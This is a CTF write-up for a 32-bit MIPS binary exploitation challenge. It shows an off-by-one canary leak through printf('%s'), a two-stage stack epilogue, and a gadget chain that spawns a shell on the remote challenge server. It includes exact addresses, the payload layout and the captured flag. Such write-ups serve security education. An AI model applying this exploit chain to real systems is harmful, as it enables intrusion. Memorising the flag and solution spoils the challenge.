# CTF Pawn PWN #Beta — vault (32-bit little-endian MIPS)

## Category
Pwn — cross-architecture (32-bit little-endian MIPS), statically-linked libc, stack-canary leak via `%s`, two-stage epilogue, `s8`+`jalr` gadget, ret2`do_system`

## Summary
`vault` (remote `169.58.126.107:5005`) is a **32-bit little-endian MIPS**
binary that is **statically linked**, **non-PIE** and **stripped**. There is no
seccomp filter, so the objective is a plain `do_system("/bin/sh")` shell.

`vuln` allocates a 104-byte frame, sets `s8 = sp`, and runs:

```
read(0, s8+28, 65)            # name   (one byte too long: 65 into a 64-byte slot)
printf("Hello, %s", s8+28)    # leaks canary[1:4] + saved s8
printf("Leave a message ...")
read(0, s8+28, 100)           # message (full control of canary / saved s8 / ra)
puts("Message received.")
canary check
epilogue @ 0x400ba8
```

The name read is one byte too long, overwriting the canary's terminator (`0x00`)
at `s8+92`. `printf("%s")` therefore prints the three remaining canary bytes and
the saved `s8` before hitting a NUL. The 100-byte message read then rewrites the
canary, saved `s8` and saved `ra`, giving a two-stage epilogue and an arbitrary
"load `a0`/`t9` from `s8`, `jalr`" primitive.

### Remote build note (important)
The handout binary is **not** the remote binary. The remote has `_gp = 0x4A9370`
(handout `0x4A9C60`) and its statically-linked libc is the handout's shifted by
`-0x480` (only the `gp` constants differ). This was proven with the
arbitrary-read primitive (two-stage epilogue → `printf("Hello, %s", target)`):

| Function | Remote address | Handout address |
|---|---|---|
| `printf` | `0x409110` | `0x409590` |
| `read` | `0x4272f0` | `0x427770` |
| `puts` | `0x40fae0` | `0x40ff60` |
| `do_system` (glibc system core) | `0x408700` | `0x408b80` |
| gadget `lw a0,64(s8); lw t9,60(s8); jalr t9` | `0x402604` | `0x402a84` |
| `vuln` | `0x400a84` | `0x400a84` |

The `.rodata`/string-base addresses also differ from the handout, so the exploit
does **not** rely on any static string — it places `/bin/sh` on the stack.

### Frame map (relative to `buf = s8+28`)
| Offset | Contents |
|---|---|
| 0..63 | filler / scratch |
| 4..7 | `do_system` (`0x408700`) — gadget `t9` source |
| 8..11 | pointer to `/bin/sh` at `buf+84` — gadget `a0` source |
| 64..67 | stack canary |
| 68..71 | saved `s8` → `X = buf-20` (stage-2 sp) |
| 72..75 | saved `ra` → `0x400ba8` (epilogue, stage 1) |
| 76..79 | stage-2 `s8` → `Y = buf-56` (gadget base) |
| 80..83 | stage-2 `ra` → `0x402604` (gadget) |
| 84..91 | `/bin/sh\0` (at `s8+112`, **above** the post-stage-2 `sp`) |

### Why the naive chain fails (and the fix)
The gadget is `lw a0,64(s8); lw t9,60(s8); jalr t9;` (delay slot `li s1,-1`).
With `s8 = buf-0x3c`, `t9 = [buf]` and `a0 = [buf+4]`. The first attempt put
`/bin/sh` at `buf+8` and it silently failed. The reason: after the epilogue
`sp = s8+104`, so a libc function invoked through the gadget runs with its frame
**below** `sp`, overwriting the message buffer at `buf = s8+28`. `do_system`'s
frame is 888 bytes, so it clobbers everything down to `s8-776`, including
`buf+8`. Placing the command string at `msg[84:92]` (= `s8+112`) instead — which
is exactly the post-stage-2 `sp` and therefore *above* `do_system`'s frame —
makes it survive.

Chain:
```
stage 1 (0x400ba8): s8 = msg[68:72] = X = buf-20, ra = msg[72:76] = 0x400ba8
stage 2 (0x400ba8): s8 = [X+96]  = msg[76:80] = Y = buf-56,
                    ra = [X+100] = msg[80:84] = 0x402604,
                    sp = X+104  = s8+112
gadget 0x402604:    t9 = [Y+60] = msg[4:8]  = do_system,
                    a0 = [Y+64] = msg[8:12] = buf+84,
                    jalr t9 -> do_system("/bin/sh")
```

## Steps
1. **Recon.** `file vault` → `ELF 32-bit LSB executable, MIPS, MIPS32 rel2,
   statically linked, stripped`. `readelf -h` shows `EXEC` (non-PIE).
   `strings -t x vault` finds `/bin/sh` (handout `0x4729a4`), but the remote
   build differs so it is not used directly.
2. **Map `vuln` (0x400a84).** `addiu sp,sp,-104; sw ra,100(sp); sw s8,96(sp);
   move s8,sp`; canary stored at `92(s8)`; name buffer `s8+28` (65-byte read);
   message buffer `s8+28` (100-byte read); epilogue `0x400ba8`:
   `move sp,s8; lw ra,100(sp); lw s8,96(sp); addiu sp,sp,104; jr ra`.
3. **Leak.** Send `'A'*64 + '\x41'` (65 bytes). The 65th byte overwrites the
   canary terminator, so `Hello, %s` prints `body = 'A'*64 + 'A' + canary[1:4] +
   saved_s8 + ...`. Recover `canary = 0x00 || body[65:68]` and
   `saved_s8 = u32(body[68:72])`; then `buf = saved_s8 - 76` (since
   `saved_s8 = s8+104` and `buf = s8+28`).
4. **Confirm the shifted build.** Use the two-stage epilogue to call
   `printf("Hello, %s", target)` and read `.text`/GOT. The GOT anchor gives
   `_gp = 0x4A9370`, and the libc bytes match the handout shifted by `-0x480`
   (only `gp` immediates changed), yielding `do_system = 0x408700` and the
   gadget at `0x402604`.
5. **Build the payload.** Fill the frame map above with
   `X = buf-20`, `Y = buf-56`, `t9 = do_system`, `a0 = buf+84`, and
   `/bin/sh\0` at `msg[84:92]`. Send all 100 bytes at once (TCP_NODELAY).
6. **Shell + flag.** `do_system("/bin/sh")` spawns a shell on the socket;
   `cat /flag/flag.txt` prints the flag.

## Reproduce
```bash
# remote (network access to 169.58.126.107:5005 required)
python3 CTF_Pawn/PWN004_beta/solve.py
# -> [+] FLAG: CTF{9d1468794bdeef6cc5325201ef334c89}
```

The solver has no local-execution mode because no `qemu-mips`/`qemu-mipsel` is
installed on the analysis host; every offset was derived statically from
`vault` plus the remote arbitrary-read oracle, and the chain was validated with
4 fresh remote runs.

## Flag
`CTF{9d1468794bdeef6cc5325201ef334c89}`
